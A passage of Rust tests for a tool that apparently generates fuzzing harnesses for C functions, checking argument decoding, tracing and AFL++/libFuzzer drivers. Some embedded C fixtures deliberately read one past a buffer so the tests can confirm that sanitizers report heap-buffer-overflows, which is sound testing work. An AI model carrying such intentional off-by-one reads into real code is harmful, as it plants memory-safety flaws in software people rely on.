        assert!(!main.contains("bhf_take_sized"), "{main}");
        assert!(!main.contains("with an explicit buffer length"), "{main}");
        assert!(!layout.buffer_len_dimension);
    }

    /// With the opt-in buffer-length dimension, a buffer without a length
    /// parameter takes a 4-byte length after the scalars, then that many bytes.
    #[test]
    fn built_c_harness_with_the_length_dimension_sizes_a_lone_buffer_from_the_input() {
        let _dimension = crate::scoped_buffer_len_dimension(true);
        let Some((_out_guard, out)) = build_c_harness(
            "widget_sized",
            &[("data", "const uint8_t *"), ("bit_index", "uint32_t")],
            "#include <stdint.h>\n\
             int widget_sized(const uint8_t *data, uint32_t bit_index) {\n\
             \x20   return data[0] + (int)bit_index;\n\
             }\n",
        ) else {
            return;
        };
        let main = fs::read_to_string(out.join("main.c")).unwrap();
        assert!(
            main.contains("with an explicit buffer length"),
            "the source names its layout"
        );
        assert_compiles_warning_free(&out);
        let input = [9, 0, 0, 0, 2, 0, 0, 0, 0xaa, 0xbb, 0xcc];
        let args = traced_args(&out, &input, Some("1"));
        assert_eq!(traced(&args, "bit_index", None)["value"], "9");
        let data = traced(&args, "data", None);
        assert_eq!(data["span"], serde_json::json!([8, 10]));
        assert_eq!(data["len"], 2);
        assert_eq!(data["preview_hex"], "aabb");
        fs::remove_dir_all(&out).ok();
    }

    /// Run the framed loop of the harness built in `out` (see
    /// [`crate::standalone_driver::run_framed`]).
    fn run_framed(out: &Path, frames: &[&[u8]]) -> (usize, std::process::ExitStatus, String) {
        crate::standalone_driver::run_framed(&out.join("main"), frames)
    }

    /// The standalone driver a C harness carries for a capsule replay passes
    /// each input in exactly its size too, in a direct harness and in one for
    /// a project's own `LLVMFuzzerTestOneInput` alike.
    #[test]
    fn standalone_c_drivers_report_a_read_one_past_the_input() {
        for (name, params) in [
            ("sum_incl", [("buf", "const uint8_t *"), ("len", "size_t")]),
            (
                "LLVMFuzzerTestOneInput",
                [("data", "const uint8_t *"), ("size", "size_t")],
            ),
        ] {
            let source = format!(
                "#include <stdint.h>\n#include <stddef.h>\n\
                 int {name}(const uint8_t *buf, size_t len) {{\n\
                 \x20   int s = 0;\n\
                 \x20   for (size_t i = 0; i <= len; i++) s += buf[i];\n\
                 \x20   return s;\n\
                 }}\n"
            );
            let Some((_out_guard, out)) = build_c_harness(name, &params, &source) else {
                return;
            };
            let main = fs::read_to_string(out.join("main.c")).unwrap();
            assert_eq!(
                main.contains("return LLVMFuzzerTestOneInput(Data, Size);"),
                name == "LLVMFuzzerTestOneInput",
                "{main}"
            );
            let Some(program) =
                crate::standalone_driver::build(&out, "clang", "main.c", &[out.join("target.c")])
            else {
                return;
            };
            crate::standalone_driver::assert_reports_a_read_one_past_the_input(&program);
            fs::remove_dir_all(&out).ok();
        }
    }

    /// A sequence harness's standalone driver passes each input in exactly
    /// its size: an input too short for a control tail runs the target once
    /// over the whole input, and a read one past it is reported.
    #[test]
    fn standalone_sequence_driver_reports_a_read_one_past_the_input() {
        let header = "#include <stddef.h>\n\
                      typedef struct widget_t { int total; } widget_t;\n\
                      int widget_open(widget_t *w);\n\
                      int widget_feed(widget_t *w, const unsigned char *buf, size_t len);\n\
                      int widget_close(widget_t *w);\n";
        let source = "#include \"widget.h\"\n\
                      int widget_open(widget_t *w) { w->total = 0; return 0; }\n\
                      int widget_feed(widget_t *w, const unsigned char *buf, size_t len) {\n\
                      \x20   for (size_t i = 0; i <= len; i++) w->total += buf[i];\n\
                      \x20   return 0;\n\
                      }\n\
                      int widget_close(widget_t *w) { w->total = 0; return 0; }\n";
        let Some((_out_guard, out, control_len)) = build_widget_sequence_harness(
            "seq-one-past",
            header,
            source,
            &[(
                "widget_feed",
                &[("buf", "const unsigned char *"), ("len", "size_t")],
            )],
        ) else {
            return;
        };
        assert!(control_len > 4, "{control_len}");
        let Some(program) =
            crate::standalone_driver::build(&out, "clang", "main.c", &[out.join("widget.c")])
        else {
            return;
        };
        crate::standalone_driver::assert_reports_a_read_one_past_the_input(&program);
        fs::remove_dir_all(&out).ok();
    }

    /// AFL++ hands the lane its testcase buffer, which is larger than any
    /// input. The lane runs each input from a heap allocation of exactly its
    /// size, so a read one past a buffer that views the input is the
    /// heap-buffer-overflow the builtin lane reports.
    #[test]
    fn built_c_afl_lane_reports_a_read_one_past_the_input() {
        let source = format!(
            "#include <stdint.h>\n#include <stddef.h>\n#include <stdio.h>\n\
             int probe(const uint8_t *buf, size_t len) {{\n{}}}\n",
            crate::standalone_driver::AFL_PROBE_BODY
        );
        let params = [("buf", "const uint8_t *"), ("len", "size_t")];
        let Some((_out_guard, out)) = build_c_harness("probe", &params, &source) else {
            return;
        };
        let main = fs::read_to_string(out.join("main.c")).unwrap();
        assert!(
            main.contains("const uint8_t * buf = (const uint8_t *)Data"),
            "{main}"
        );
        for compiler in ["clang", "afl-clang-fast"] {
            if let Some(program) = crate::standalone_driver::build_afl(&out, "AFLPP_CC", compiler) {
                crate::standalone_driver::assert_afl_reports_a_read_one_past_the_input(&program);
            }
        }
        if let Some(program) = crate::standalone_driver::build_afl_loop(
            &out,
            "clang",
            "main.c",
            &[out.join("target.c")],
            crate::standalone_driver::AFL_LOOP_INPUTS,
        ) {
            crate::standalone_driver::assert_afl_loop_reports_only_past_each_input(&program);
        }
        fs::remove_dir_all(&out).ok();
    }

    /// The AFL++ lane of a sequence harness runs each input from an
    /// exact-length heap allocation too: an input too short for a control
    /// tail runs the target once over the whole input.
    #[test]
    fn built_sequence_afl_lane_reports_a_read_one_past_the_input() {
        let header = "#include <stddef.h>\n\
                      typedef struct widget_t { int total; } widget_t;\n\
                      int widget_open(widget_t *w);\n\
                      int widget_feed(widget_t *w, const unsigned char *buf, size_t len);\n\
                      int widget_close(widget_t *w);\n";
        let source = format!(
            "#include <stdio.h>\n#include \"widget.h\"\n\
             int widget_open(widget_t *w) {{ w->total = 0; return 0; }}\n\
             int widget_feed(widget_t *w, const unsigned char *buf, size_t len) {{\n\
             \x20   (void)w;\n{}}}\n\
             int widget_close(widget_t *w) {{ w->total = 0; return 0; }}\n",
            crate::standalone_driver::AFL_PROBE_BODY
        );
        let Some((_out_guard, out, control_len)) = build_widget_sequence_harness(
            "seq-afl-probe",
            header,
            &source,
            &[(
                "widget_feed",
                &[("buf", "const unsigned char *"), ("len", "size_t")],
            )],
        ) else {
            return;
        };
        assert!(control_len > 8, "{control_len}");
        for compiler in ["clang", "afl-clang-fast"] {
            if let Some(program) = crate::standalone_driver::build_afl(&out, "AFLPP_CC", compiler) {
                crate::standalone_driver::assert_afl_reports_a_read_one_past_the_input(&program);
            }
        }
        if let Some(program) = crate::standalone_driver::build_afl_loop(
            &out,
            "clang",
            "main.c",
            &[out.join("widget.c")],
            crate::standalone_driver::AFL_LOOP_INPUTS,
        ) {
            crate::standalone_driver::assert_afl_loop_reports_only_past_each_input(&program);
        }
        fs::remove_dir_all(&out).ok();
    }

    /// The element type the typed-array element tests decode: scalars, a C
    /// string the harness frees, and a pointer field whose pointee the harness
    /// gives storage of its own, per element.
    const ELEMENT_HEADER: &str = "#include <stddef.h>\n\
         typedef struct item_t { int a; int b; const char *label; int *weight; } item_t;\n";

    /// The input an element test feeds: a count of 2 (a 64-bit LE value),
    /// element 0 all zero, then element 1 with `a` = `second_a` and a weight
    /// of 7. Per element: `a`, `b`, a 16-bit LE label length (0) and the
    /// weight.
    fn two_elements(second_a: &[u8; 4]) -> Vec<u8> {
        let mut input = 2u64.to_le_bytes().to_vec();
        input.extend_from_slice(&[0; 4 + 4 + 2 + 4]);
        input.extend_from_slice(second_a);
        input.extend_from_slice(&[0; 4]);
        input.extend_from_slice(&[0; 2]);
        input.extend_from_slice(&7i32.to_le_bytes());
        input
    }

    /// A struct with a `const` member builds, as a typed-array element, a
    /// lone pointee and a by-value parameter. In the heap storage the harness
    /// gives an element or a lone pointee, a `const` member is decoded too,
    /// through a copy; a by-value parameter leaves it zero. Either way the
    /// other members come from the input.
    #[test]
    fn built_c_harness_decodes_structs_with_const_members() {
        let header = "#include <stddef.h>\n\
             typedef struct item_t { const int id; int a; } item_t;\n\
             int check_items(const item_t *items, size_t count);\n\
             int check_one(const item_t *item);\n\
             int check_copy(item_t item);\n";
        let source = "#include <stdlib.h>\n#include \"widget.h\"\n\
             int check_items(const item_t *items, size_t count) {\n\
             \x20   for (size_t i = 0; i < count; i++)\n\
             \x20       if (items[i].id == 0x01020304 && items[i].a == 0x41414141) abort();\n\
             \x20   return 0;\n\
             }\n\
             int check_one(const item_t *item) {\n\
             \x20   if (item->id == 0x01020304 && item->a == 0x41414141) abort();\n\
             \x20   return 0;\n\
             }\n\
             int check_copy(item_t item) {\n\
             \x20   if (item.a == 0x41414141) abort();\n\
             \x20   return item.id;\n\
             }\n";
        let id = 0x0102_0304i32.to_le_bytes();
        let element = |a: &[u8; 4]| {
            let mut input = 2u64.to_le_bytes().to_vec();
            input.extend_from_slice(&[0; 8]);
            input.extend_from_slice(&id);
            input.extend_from_slice(a);
            input
        };
        let lone = |a: &[u8; 4]| [&id[..], a].concat();
        let cases = [
            (
                "check_items",
                vec![("items", "const item_t *"), ("count", "size_t")],
                element(b"AAAA"),
                element(b"AAAB"),
            ),
            (
                "check_one",
                vec![("item", "const item_t *")],
                lone(b"AAAA"),
                lone(b"AAAB"),
            ),
            (
                "check_copy",
                vec![("item", "item_t")],
                b"AAAA".to_vec(),
                b"AAAB".to_vec(),
            ),
        ];
        for (name, params, reached, clean) in cases {
            let Some((_out_guard, out)) = build_c_harness_in(name, &params, source, Some(header))
            else {
                return;
            };
            let run = |input: &[u8]| {
                let path = out.join("const-member.bin");
                fs::write(&path, input).unwrap();
                crate::harness_command(out.join("main"))
                    .arg(&path)
                    .env_remove("BHF_TRACE_ARGS")
                    .output()
                    .unwrap()
            };
            let hit = run(&reached);
            assert!(
                !hit.status.success(),
                "{name}: the members come from the input: {}",
                String::from_utf8_lossy(&hit.stderr)
            );
            for input in [clean, Vec::new()] {
                let ok = run(&input);
                let stderr = String::from_utf8_lossy(&ok.stderr);
                assert!(
                    ok.status.success() && !stderr.contains("Sanitizer"),
                    "{name} on {input:02x?}: {}: {stderr}",
                    ok.status
                );
            }
            fs::remove_dir_all(&out).ok();
        }
    }

    /// Every kind of `const` member builds, as a typed-array element, a lone
    /// pointee and a by-value parameter: a `const` pointer, array, array of
    /// pointers, enum, struct and typedef'd callback (decoded through a copy
    /// in heap storage), a `const` bit-field and an inline `const` callback
    /// (left zero everywhere), beside a callback whose parameter is `const`
    /// (a trampoline). What the copied members own is freed through them.
    #[test]
    fn built_c_harness_builds_every_kind_of_const_member() {
        let header = "#include <stddef.h>\n\
             typedef void (*note_fn)(int);\n\
             typedef enum { RED, GREEN } color_t;\n\
             typedef struct inner_t { const int k; int v; char *name; } inner_t;\n\
             typedef struct edge_t {\n\
             \x20   int a;\n\
             \x20   char *const tag;\n\
             \x20   const int tbl[2];\n\
             \x20   unsigned char *const bufs[2];\n\
             \x20   const unsigned flags : 3;\n\
             \x20   void (*const hook)(int);\n\
             \x20   void (*cb)(const int);\n\
             \x20   const note_fn fixed;\n\
             \x20   const color_t color;\n\
             \x20   const inner_t in;\n\
             \x20   inner_t nested;\n\
             \x20   const inner_t *ptr;\n\
             } edge_t;\n\
             int check_edges(const edge_t *edges, size_t count);\n\
             int check_edge(const edge_t *edge);\n\
             int check_edge_copy(edge_t edge);\n";
        let source = "#include <stdlib.h>\n#include \"widget.h\"\n\
             static int check(const edge_t *e) {\n\
             \x20   if (e->cb) e->cb(1);\n\
             \x20   if (e->fixed) e->fixed(2);\n\
             \x20   if (e->hook || e->flags) abort();\n\
             \x20   if (e->a == 0x41414141) abort();\n\
             \x20   return e->tbl[0] ^ e->in.k ^ e->nested.v ^ (e->ptr ? e->ptr->k : 0);\n\
             }\n\
             int check_edges(const edge_t *edges, size_t count) {\n\
             \x20   int sum = 0;\n\
             \x20   for (size_t i = 0; i < count; i++) sum ^= check(&edges[i]);\n\
             \x20   return sum;\n\
             }\n\
             int check_edge(const edge_t *edge) { return check(edge); }\n\
             int check_edge_copy(edge_t edge) { return check(&edge); }\n";
        let one = |a: &[u8; 4]| [&1u64.to_le_bytes()[..], a].concat();
        let cases = [
            (
                "check_edges",
                vec![("edges", "const edge_t *"), ("count", "size_t")],
                one(b"AAAA"),
                one(b"AAAB"),
            ),
            (
                "check_edge",
                vec![("edge", "const edge_t *")],
                b"AAAA".to_vec(),
                b"AAAB".to_vec(),
            ),
            (
                "check_edge_copy",
                vec![("edge", "edge_t")],
                b"AAAA".to_vec(),
                b"AAAB".to_vec(),
            ),
        ];
        for (name, params, reached, clean) in cases {
            let Some((_out_guard, out)) = build_c_harness_in(name, &params, source, Some(header))
            else {
                return;
            };
            let run = |input: &[u8]| {
                let path = out.join("const-member.bin");
                fs::write(&path, input).unwrap();
                crate::harness_command(out.join("main"))
                    .arg(&path)
                    .env_remove("BHF_TRACE_ARGS")
                    .output()
                    .unwrap()
            };
            let hit = run(&reached);
            assert!(
                !hit.status.success(),
                "{name}: the first member comes from the input: {}",
                String::from_utf8_lossy(&hit.stderr)
            );
            for input in [clean, vec![0x7f; 256], Vec::new()] {
                let ok = run(&input);
                let stderr = String::from_utf8_lossy(&ok.stderr);
                assert!(
                    ok.status.success() && !stderr.contains("Sanitizer"),
                    "{name} on {input:02x?}: {}: {stderr}",
                    ok.status
                );
            }
            fs::remove_dir_all(&out).ok();
        }
    }

    /// Every element of a typed array is decoded from the input as the
    /// standalone decoder decodes a lone element (its pointer fields
    /// included), in either parameter order: a check on the second element's
    /// fields is reachable, and the strings the elements own are freed.
    #[test]
    fn built_c_harness_decodes_every_element_of_a_typed_array() {
        let body = "\x20   int s = 0;\n\
             \x20   for (size_t i = 0; i < N; i++) {\n\
             \x20       if (A[i].label) s += (int)strlen(A[i].label);\n\
             \x20       if (A[i].a == 0x41414141 && A[i].weight && *A[i].weight == 7) abort();\n\
             \x20   }\n\
             \x20   return s;\n";
        for (name, params, signature) in [
            (
                "check_items",
                [("items", "const item_t *"), ("count", "size_t")],
                "int check_items(const item_t *items, size_t count)",
            ),
            (
                "check_rev",
                [("nmatch", "size_t"), ("pmatch", "item_t *")],
                "int check_rev(size_t nmatch, item_t *pmatch)",
            ),
        ] {
            let (array, count) = if name == "check_items" {
                ("items", "count")
            } else {
                ("pmatch", "nmatch")
            };
            let header = format!("{ELEMENT_HEADER}{signature};\n");
            let source = format!(
                "#include <stdlib.h>\n#include <string.h>\n#include \"widget.h\"\n\
                 {signature} {{\n{}}}\n",
                body.replace("A[", &format!("{array}["))
                    .replace(" N;", &format!(" {count};"))
            );
            let Some((_out_guard, out)) = build_c_harness_in(name, &params, &source, Some(&header))
            else {
                return;
            };
            let run = |input: &[u8]| {
                let path = out.join("elements.bin");
                fs::write(&path, input).unwrap();
                crate::harness_command(out.join("main"))
                    .arg(&path)
                    .env_remove("BHF_TRACE_ARGS")
                    .output()
                    .unwrap()
            };
            let reached = run(&two_elements(b"AAAA"));
            assert!(
                !reached.status.success(),
                "{name}: the second element's fields come from the input: {}",
                String::from_utf8_lossy(&reached.stderr)
            );
            for input in [two_elements(b"AAAB"), Vec::new(), vec![0xff; 8]] {
                let clean = run(&input);
                let stderr = String::from_utf8_lossy(&clean.stderr);
                assert!(
                    clean.status.success() && !stderr.contains("Sanitizer"),
                    "{name} on {input:02x?}: {}: {stderr}",
                    clean.status
                );
            }
            fs::remove_dir_all(&out).ok();
        }
    }

    /// The driver passes each input in a heap allocation of exactly its size,
    /// on replay and in the framed fuzz loop alike, so a read one past a
    /// buffer that views the input is a heap overflow the sanitizer reports,
    /// as it is under libFuzzer; a correct function runs clean on every size.
    #[test]
    fn built_c_harness_reports_a_read_one_past_a_buffer_that_views_the_input() {
        let params = [("buf", "const uint8_t *"), ("len", "size_t")];
        let Some((_out_guard, out)) = build_c_harness(
            "sum_incl",
            &params,
            "#include <stdint.h>\n#include <stddef.h>\n\
             int sum_incl(const uint8_t *buf, size_t len) {\n\
             \x20   int s = 0;\n\
             \x20   for (size_t i = 0; i <= len; i++) s += buf[i];\n\
             \x20   return s;\n\
             }\n",
        ) else {
            return;
        };
        let main = fs::read_to_string(out.join("main.c")).unwrap();
        assert!(
            main.contains("const uint8_t * buf = (const uint8_t *)Data"),
            "the buffer views the input:\n{main}"
        );
        let path = out.join("abcd.bin");
        fs::write(&path, b"ABCD").unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&path)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&run.stderr);
        assert!(
            !run.status.success()
                && stderr.contains("heap-buffer-overflow")
                && stderr.contains("4-byte region"),
            "file replay: {stderr}"
        );
        let (synced, status, stderr) = run_framed(&out, &[b"ABCD"]);
        assert_eq!(synced, 0, "no sync byte after the over-read: {stderr}");
        assert!(
            !status.success() && stderr.contains("heap-buffer-overflow"),
            "framed loop: {status}: {stderr}"
        );
        fs::remove_dir_all(&out).ok();

        let Some((_out_guard, out)) = build_c_harness(
            "sum_excl",
            &params,
            "#include <stdint.h>\n#include <stddef.h>\n\
             int sum_excl(const uint8_t *buf, size_t len) {\n\
             \x20   int s = 0;\n\
             \x20   for (size_t i = 0; i < len; i++) s += buf[i];\n\
             \x20   return s;\n\
             }\n",
        ) else {
            return;
        };
        let large = vec![0x41u8; 4096];
        let (synced, status, stderr) = run_framed(&out, &[b"", b"A", &large]);
        assert_eq!(synced, 3, "{stderr}");
        assert!(status.success(), "{status}: {stderr}");
        let empty = out.join("empty.bin");
        fs::write(&empty, b"").unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&empty)
            .output()
            .unwrap();
        assert!(
            run.status.success(),
            "{}",
            String::from_utf8_lossy(&run.stderr)
        );
        fs::remove_dir_all(&out).ok();
    }

    /// With the buffer-length dimension, a lone read-only buffer is a heap
    /// copy of exactly its slice: no 8-byte floor and no NUL past it, so a
    /// read past a short slice is a heap overflow the sanitizer reports. An
    /// empty slice is one zeroed byte.
    #[test]
    fn built_c_harness_with_the_length_dimension_gives_a_lone_buffer_exactly_its_bytes() {
        let _dimension = crate::scoped_buffer_len_dimension(true);
        // 4 bytes for `a`, the 4-byte slice length 1, then the slice.
        let one_byte = [0, 0, 0, 0, 1, 0, 0, 0, 0xaa];
        let Some((_out_guard, out)) = build_c_harness(
            "read_word",
            &[("p", "const uint8_t *"), ("a", "uint32_t")],
            "#include <stdint.h>\n#include <string.h>\n\
             uint32_t read_word(const uint8_t *p, uint32_t a) {\n\
             \x20   uint32_t v;\n\
             \x20   memcpy(&v, p, 4);\n\
             \x20   return v + a;\n\
             }\n",
        ) else {
            return;
        };
        let path = out.join("short.bin");
        fs::write(&path, one_byte).unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&path)
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&run.stderr);
        assert!(
            !run.status.success()
                && stderr.contains("heap-buffer-overflow")
                && stderr.contains("1-byte region"),
            "{stderr}"
        );
        fs::remove_dir_all(&out).ok();

        let Some((_out_guard, out)) = build_c_harness(
            "peek",
            &[("p", "const uint8_t *"), ("a", "uint32_t")],
            "#include <stdint.h>\n\
             int peek(const uint8_t *p, uint32_t a) { return p[0] + (int)a; }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let args = traced_args(&out, &one_byte, Some("1"));
        let p = traced(&args, "p", None);
        assert_eq!(p["len"], 1, "{args:#?}");
        assert_eq!(p["alloc_size"], 1, "{args:#?}");
        assert_eq!(p["span"], serde_json::json!([8, 9]));
        // An empty slice: one zeroed byte, so reading byte 0 stays quiet.
        let args = traced_args(&out, &[0; 8], Some("1"));
        let p = traced(&args, "p", None);
        assert_eq!(p["len"], 0, "{args:#?}");
        assert_eq!(p["alloc_size"], 1, "{args:#?}");
        fs::remove_dir_all(&out).ok();
    }

    /// A call whose parameters all use the whole input captures no cursor
    /// positions, so a `-Wall -Werror` build stays clean.
    #[test]
    fn built_c_harness_without_cursor_parameters_traces_cleanly() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_feed",
            &[("buf", "const unsigned char *"), ("len", "size_t")],
            "#include <stddef.h>\n\
             int widget_feed(const unsigned char *buf, size_t len) {\n\
             \x20   return len ? buf[0] : 0;\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let args = traced_args(&out, b"abc", Some("1"));
        assert_eq!(
            traced(&args, "buf", None)["span"],
            serde_json::json!([0, 3])
        );
        assert_eq!(traced(&args, "len", None)["value"], "3");
        fs::remove_dir_all(&out).ok();
    }

    /// A `(length pointer, output buffer)` pair after a cursor scalar: the
    /// length's decl declares the buffer too, so the buffer (which has no decl
    /// of its own) is decoded and traced after it, and the harness builds.
    #[test]
    fn built_c_harness_traces_a_reverse_output_pair_after_a_scalar() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_decode",
            &[
                ("level", "int"),
                ("out_len", "size_t *"),
                ("out", "unsigned char *"),
            ],
            "#include <stddef.h>\n\
             int widget_decode(int level, size_t *out_len, unsigned char *out) {\n\
             \x20   if (*out_len) out[0] = (unsigned char)level;\n\
             \x20   *out_len = 1;\n\
             \x20   return level;\n\
             }\n",
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let args = traced_args(&out, &[4, 0, 0, 0, 0xaa], Some("1"));
        let level = traced(&args, "level", None);
        assert_eq!(level["value"], "4");
        assert_eq!(level["span"], serde_json::json!([0, 4]));
        assert!(traced(&args, "out", None)["ptr"]
            .as_str()
            .unwrap()
            .starts_with("0x"));
        assert_eq!(traced(&args, "out_len", Some("after"))["value"], "1");
        fs::remove_dir_all(&out).ok();
    }

    /// A struct whose fields are named like the harness's `Data` and `Size`
    /// is decoded from the cursor like any other struct: its field accesses
    /// are not the whole input, and the harness builds.
    #[test]
    fn built_c_harness_decodes_a_struct_with_fields_named_like_the_input() {
        let header =
            "typedef struct widget_hdr { unsigned int Size; unsigned int Data; } widget_hdr;\n\
                      int widget_check(const widget_hdr *hdr, int level);\n";
        let Some((_out_guard, out)) = build_c_harness_in(
            "widget_check",
            &[("hdr", "const widget_hdr *"), ("level", "int")],
            "#include \"widget.h\"\n\
             int widget_check(const widget_hdr *hdr, int level) {\n\
             \x20   return (int)(hdr->Size + hdr->Data) + level;\n\
             }\n",
            Some(header),
        ) else {
            return;
        };
        assert_compiles_warning_free(&out);
        let input = [1, 0, 0, 0, 2, 0, 0, 0, 3, 0, 0, 0];
        let args = traced_args(&out, &input, Some("1"));
        assert_eq!(
            traced(&args, "hdr", None)["span"],
            serde_json::json!([0, 8])
        );
        let level = traced(&args, "level", None);
        assert_eq!(level["value"], "3");
        assert_eq!(level["span"], serde_json::json!([8, 12]));
        fs::remove_dir_all(&out).ok();
    }

    /// A one-letter buffer name that begins other identifiers in its own decl
    /// (`s` and `size_t`) still gives the scalars after it their own bytes.
    #[test]
    fn built_c_harness_keeps_a_short_buffer_name_apart_from_the_scalars() {
        let Some((_out_guard, out)) = build_c_harness(
            "widget_sum",
            &[("s", "const unsigned char *"), ("stride", "size_t")],
            "#include <stddef.h>\n\
             int widget_sum(const unsigned char *s, size_t stride) {\n\
             \x20   return s[0] + (int)stride;\n\
             }\n",
        ) else {
            return;
        };
        let args = traced_args(&out, &[5, 0, 0, 0, 0, 0, 0, 0, 0xaa, 0xbb], Some("1"));
        let stride = traced(&args, "stride", None);
        assert_eq!(stride["value"], "5");
        assert_eq!(stride["span"], serde_json::json!([0, 8]));
        let s = traced(&args, "s", None);
        assert_eq!(s["span"], serde_json::json!([8, 10]));
        assert_eq!(s["preview_hex"], "aabb");
        fs::remove_dir_all(&out).ok();
    }

    /// A correct function summing `count` bytes runs clean under its harness
    /// when the count is named `nElem` or `cb`: the harness gives it the
    /// buffer's own length, never an independent value that overruns it.
    #[test]
    fn built_c_harness_binds_run_together_and_win32_counts_to_their_buffer() {
        let header = "#include <stdint.h>\n#include <stddef.h>\n\
             typedef unsigned char BYTE;\n\
             typedef unsigned long DWORD;\n\
             int sum_items(const uint8_t *buf, size_t nElem);\n\
             int sum_bytes(const BYTE *pb, DWORD cb);\n";
        for (name, params, body) in [
            (
                "sum_items",
                [("buf", "const uint8_t *"), ("nElem", "size_t")],
                "int sum_items(const uint8_t *buf, size_t nElem) {\n\
                 \x20   int s = 0;\n\
                 \x20   for (size_t i = 0; i < nElem; i++) s += buf[i];\n\
                 \x20   return s;\n\
                 }\n",
            ),
            (
                "sum_bytes",
                [("pb", "const BYTE *"), ("cb", "DWORD")],
                "int sum_bytes(const BYTE *pb, DWORD cb) {\n\
                 \x20   int s = 0;\n\
                 \x20   for (DWORD i = 0; i < cb; i++) s += pb[i];\n\
                 \x20   return s;\n\
                 }\n",
            ),
        ] {
            let Some((_out_guard, out)) = build_c_harness_in(
                name,
                &params,
                &format!("#include \"widget.h\"\n{body}"),
                Some(header),
            ) else {
                return;
            };
            for input in [&b"A"[..], b"", &[0xff; 24]] {
                let args = traced_args(&out, input, Some("1"));
                let length = traced(&args, params[1].0, None);
                assert_eq!(
                    length["value"],
                    input.len().to_string(),
                    "{name} on {input:02x?}: {args:#?}"
                );
            }
            fs::remove_dir_all(&out).ok();
        }
    }

    /// With BHF_TRACE_ARGS=1 a built sequence harness prints each operation's
    /// decoded arguments, with spans in the argument region at the front of
    /// the input.
    #[test]
    fn built_sequence_harness_traces_operation_arguments() {
        let tools = ["make", "clang"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools {
            eprintln!("skipping sequence trace e2e: clang/make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("seq-trace");
        let header = "typedef struct widget_t { int total; } widget_t;\n\
                      int widget_open(widget_t *w);\n\
                      int widget_push(widget_t *w, int value);\n\
                      int widget_close(widget_t *w);\n";
        fs::write(out.join("widget.h"), header).unwrap();
        fs::write(
            out.join("widget.c"),
            "#include \"widget.h\"\n\
             int widget_open(widget_t *w) { w->total = 0; return 0; }\n\
             int widget_push(widget_t *w, int value) { w->total += value; return 0; }\n\
             int widget_close(widget_t *w) { w->total = 0; return 0; }\n",
        )
        .unwrap();
        let step = |name: &str, params: Vec<CParameter>| CLifecycleStep {
            name: name.to_owned(),
            params,
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-SEQTRACE".to_owned(),
            output_dir: out.clone(),
            source_path: out.join("widget.c"),
            target: cfunction("widget_push"),
            handle_type: "widget_t".to_owned(),
            handle_param_type: "widget_t *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(step("widget_open", Vec::new())),
            op_steps: vec![step(
                "widget_push",
                vec![CParameter {
                    name: "value".to_owned(),
                    c_type: "int".to_owned(),
                }],
            )],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(step("widget_close", Vec::new())),
            target_includes: vec!["widget.h".to_owned()],
            target_includes_dirs: vec![out.clone()],
            target_sources: vec![out.join("widget.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("../../c_runtime")
                .canonicalize()
                .expect("c_runtime dir"),
            type_defs: vec![c_parser::parse_c_type_defs(header).unwrap()],
        };
        generate_c_sequence_harness(args).unwrap();
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let layout: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(out.join(SEQUENCE_LAYOUT_FILE)).unwrap())
                .unwrap();
        let control_len = layout["control_len"].as_u64().unwrap() as usize;
        // Argument bytes, then the program: one step, slot 0 selecting op 0.
        let mut input = vec![7, 0, 0, 0];
        let mut control = vec![0u8; control_len];
        control[0] = 1;
        control[1] = 1;
        input.extend_from_slice(&control);
        let args = traced_args(&out, &input, Some("1"));
        let value = traced(&args, "value", None);
        assert_eq!(value["call"], "widget_push");
        assert_eq!(value["i"], 1);
        assert_eq!(value["value"], "7");
        assert_eq!(value["span"], serde_json::json!([0, 4]));
        fs::remove_dir_all(&out).ok();
    }

    /// Generate and `make main` a sequence harness over a `widget_t` handle
    /// whose operations are `ops` (name, then the parameters after the
    /// handle), declared in `header` and defined in `source`. Returns the
    /// harness directory and its control-tail length, or `None` (skipping)
    /// when clang or make is missing.
    fn build_widget_sequence_harness(
        name: &str,
        header: &str,
        source: &str,
        ops: &[(&str, &[(&str, &str)])],
    ) -> Option<(tempfile::TempDir, PathBuf, usize)> {
        let tools = ["make", "clang"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools {
            eprintln!("skipping {name} build: clang/make unavailable");
            return None;
        }
        let (_out_guard, out) = temp_dir(name);
        fs::write(out.join("widget.h"), header).unwrap();
        fs::write(out.join("widget.c"), source).unwrap();
        let step = |name: &str, params: Vec<CParameter>| CLifecycleStep {
            name: name.to_owned(),
            params,
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let op_steps = ops
            .iter()
            .map(|(op, params)| {
                let params = params
                    .iter()
                    .map(|(name, c_type)| CParameter {
                        name: (*name).to_owned(),
                        c_type: (*c_type).to_owned(),
                    })
                    .collect();
                step(op, params)
            })
            .collect();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: format!("H-{name}"),
            output_dir: out.clone(),
            source_path: out.join("widget.c"),
            target: cfunction(ops[0].0),
            handle_type: "widget_t".to_owned(),
